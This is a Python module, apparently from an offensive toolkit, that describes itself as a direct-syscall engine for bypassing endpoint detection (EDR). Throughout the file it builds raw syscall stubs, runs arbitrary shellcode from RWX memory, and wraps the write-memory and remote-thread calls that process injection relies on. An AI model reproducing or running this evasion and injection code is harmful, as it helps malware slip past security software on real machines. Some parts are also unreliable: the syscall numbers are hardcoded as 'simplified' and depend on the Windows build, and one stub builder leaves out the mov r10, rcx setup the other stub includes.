"""
Syscall Engine — Direct syscall execution for EDR bypass
"""

import ctypes
import ctypes.wintypes
import platform
import struct
from typing import Dict, List, Optional, Any, Tuple

import sys
import os as _os
sys.path.append(_os.path.dirname(_os.path.dirname(_os.path.abspath(__file__))))


class SyscallEngine:
    """
    Direct syscall execution engine
    
    Methods:
    - Syscall number resolution
    - Syscall execution (x64/x86)
    - Memory allocation via syscalls
    - Thread creation via syscalls
    - Process operations via syscalls
    """
    
    # Syscall numbers for Windows (simplified)
    SYSCALL_NUMBERS = {
        "NtAllocateVirtualMemory": 0x18,
        "NtProtectVirtualMemory": 0x1A,
        "NtCreateThreadEx": 0x29,
        "NtOpenProcess": 0x26,
        "NtWriteVirtualMemory": 0x3D,
        "NtReadVirtualMemory": 0x3C,
        "NtClose": 0x0F,
        "NtOpenThread": 0x3E,
        "NtQueueApcThread": 0x52,
        "NtTerminateProcess": 0x2C,
        "NtQueryInformationProcess": 0x1E,
        "NtQuerySystemInformation": 0x22,
        "NtCreateFile": 0x30,
        "NtDeleteFile": 0x34,
    }
    
    @staticmethod
    def get_syscall_number(name: str) -> Optional[int]:
        """
        Get syscall number by name
        
        Args:
            name: Syscall name
            
        Returns:
            Syscall number or None
        """
        return SyscallEngine.SYSCALL_NUMBERS.get(name)
    
    @staticmethod
    def get_syscall_stub(name: str) -> bytes:
        """
        Get syscall stub (x64)
        
        Args:
            name: Syscall name
            
        Returns:
            Syscall stub bytes
        """
        syscall_num = SyscallEngine.get_syscall_number(name)
        if syscall_num is None:
            return b""
        
        # x64 syscall stub: mov r10, rcx; mov eax, syscall_num; syscall; ret
        stub = b"\x4C\x8B\xD1"  # mov r10, rcx
        stub += b"\xB8" + struct.pack("<I", syscall_num)  # mov eax, syscall_num
        stub += b"\x0F\x05"  # syscall
        stub += b"\xC3"  # ret
        return stub
    
    @staticmethod
    def execute_syscall(name: str, *args) -> int:
        """
        Execute a syscall
        
        Args:
            name: Syscall name
            *args: Syscall arguments
            
        Returns:
            NTSTATUS
        """
        syscall_num = SyscallEngine.get_syscall_number(name)
        if syscall_num is None:
            return 0xFFFFFFFF  # STATUS_UNSUCCESSFUL
        
        # Create syscall stub
        stub = SyscallEngine.get_syscall_stub(name)
        
        # Allocate executable memory
        import ctypes
        kernel32 = ctypes.WinDLL('kernel32')
        
        stub_ptr = kernel32.VirtualAlloc(
            0, len(stub), 0x1000, 0x40  # MEM_COMMIT | PAGE_EXECUTE_READWRITE
        )
        
        if not stub_ptr:
            return 0xFFFFFFFF
        
        # Write stub
        ctypes.memmove(stub_ptr, stub, len(stub))
        
        # Create function pointer
        func = ctypes.CFUNCTYPE(ctypes.c_uint32, *([ctypes.c_void_p] * len(args)))(
            stub_ptr
        )
        
        # Execute syscall
        result = func(*args)
        
        # Clean up
        kernel32.VirtualFree(stub_ptr, 0, 0x8000)
        
        return result
    
    @staticmethod
    def execute_assembler(asm_code: bytes) -> bool:
        """
        Execute raw assembler code
        
        Args:
            asm_code: Assembler code bytes
            
        Returns:
            True if successful
        """
        try:
            import ctypes
            kernel32 = ctypes.WinDLL('kernel32')
            
            # Allocate executable memory
            ptr = kernel32.VirtualAlloc(
                0, len(asm_code), 0x1000, 0x40
            )
            
            if not ptr:
                return False
            
            # Write code
            ctypes.memmove(ptr, asm_code, len(asm_code))
            
            # Execute
            func = ctypes.CFUNCTYPE(ctypes.c_uint32)(ptr)
            result = func()
            
            # Clean up
            kernel32.VirtualFree(ptr, 0, 0x8000)
            
            return result == 0
        except:
            return False
    
    @staticmethod
    def allocate_memory_syscall(size: int) -> Tuple[Optional[int], int]:
        """
        Allocate memory using NtAllocateVirtualMemory
        
        Args:
            size: Memory size
            
        Returns:
            (address, status) tuple
        """
        import ctypes
        
        process = ctypes.windll.kernel32.GetCurrentProcess()
        base_addr = ctypes.c_void_p(0)
        region_size = ctypes.c_size_t(size)
        
        status = SyscallEngine.execute_syscall(
            "NtAllocateVirtualMemory",
            process,
            ctypes.byref(base_addr),
            0,
            ctypes.byref(region_size),
            0x1000,  # MEM_COMMIT
            0x40     # PAGE_EXECUTE_READWRITE
        )
        
        return base_addr.value if status == 0 else None, status
    
    @staticmethod
    def protect_memory_syscall(addr: int, size: int, protect: int) -> Tuple[int, int]:
        """
        Protect memory using NtProtectVirtualMemory
        
        Args:
            addr: Memory address
            size: Memory size
            protect: Protection flags
            
        Returns:
            (old_protect, status) tuple
        """
        import ctypes
        
        process = ctypes.windll.kernel32.GetCurrentProcess()
        base_addr = ctypes.c_void_p(addr)
        region_size = ctypes.c_size_t(size)
        old_protect = ctypes.c_uint32(0)
        
        status = SyscallEngine.execute_syscall(
            "NtProtectVirtualMemory",
            process,
            ctypes.byref(base_addr),
            ctypes.byref(region_size),
            protect,
            ctypes.byref(old_protect)
        )
        
        return old_protect.value, status
    
    @staticmethod
    def write_memory_syscall(process_handle: int, base_addr: int, data: bytes) -> Tuple[int, int]:
        """
        Write memory using NtWriteVirtualMemory
        
        Args:
            process_handle: Process handle
            base_addr: Base address
            data: Data to write
            
        Returns:
            (bytes_written, status) tuple
        """
        import ctypes
        
        buffer = ctypes.create_string_buffer(data)
        buffer_size = ctypes.c_size_t(len(data))
        bytes_written = ctypes.c_size_t(0)
        
        status = SyscallEngine.execute_syscall(
            "NtWriteVirtualMemory",
            process_handle,
            base_addr,
            buffer,
            buffer_size,
            ctypes.byref(bytes_written)
        )
        
        return bytes_written.value, status
    
    @staticmethod
    def create_thread_syscall(process_handle: int, start_addr: int, param: int = 0) -> Tuple[int, int]:
        """
        Create thread using NtCreateThreadEx
        
        Args:
            process_handle: Process handle
            start_addr: Start address
            param: Parameter
            
        Returns:
            (thread_handle, status) tuple
        """
        import ctypes
        
        thread_handle = ctypes.c_void_p(0)
        
        status = SyscallEngine.execute_syscall(
            "NtCreateThreadEx",
            ctypes.byref(thread_handle),
            0x1FFFFF,  # THREAD_ALL_ACCESS
            None,
            process_handle,
            start_addr,
            param,
            0,
            0,
            0,
            None
        )
        
        return thread_handle.value, status
    
    @staticmethod
    def get_syscall_asm(name: str, args: List[Any]) -> bytes:
        """
        Get raw syscall assembler code
        
        Args:
            name: Syscall name
            args: Arguments
            
        Returns:
            Assembler code bytes
        """
        syscall_num = SyscallEngine.get_syscall_number(name)
        if syscall_num is None:
            return b""
        
        # Build syscall stub with arguments
        # For x64: rcx, rdx, r8, r9, stack
        asm = b""
        
        # Move arguments to registers
        for i, arg in enumerate(args):
            if i == 0:
                asm += b"\x48\xB9" + struct.pack("<Q", arg)  # mov rcx, arg
            elif i == 1:
                asm += b"\x48\xBA" + struct.pack("<Q", arg)  # mov rdx, arg
            elif i == 2:
                asm += b"\x49\xB8" + struct.pack("<Q", arg)  # mov r8, arg
            elif i == 3:
                asm += b"\x49\xB9" + struct.pack("<Q", arg)  # mov r9, arg
        
        # Syscall instruction
        asm += b"\xB8" + struct.pack("<I", syscall_num)  # mov eax, syscall_num
        asm += b"\x0F\x05"  # syscall
        asm += b"\xC3"  # ret
        
        return asm
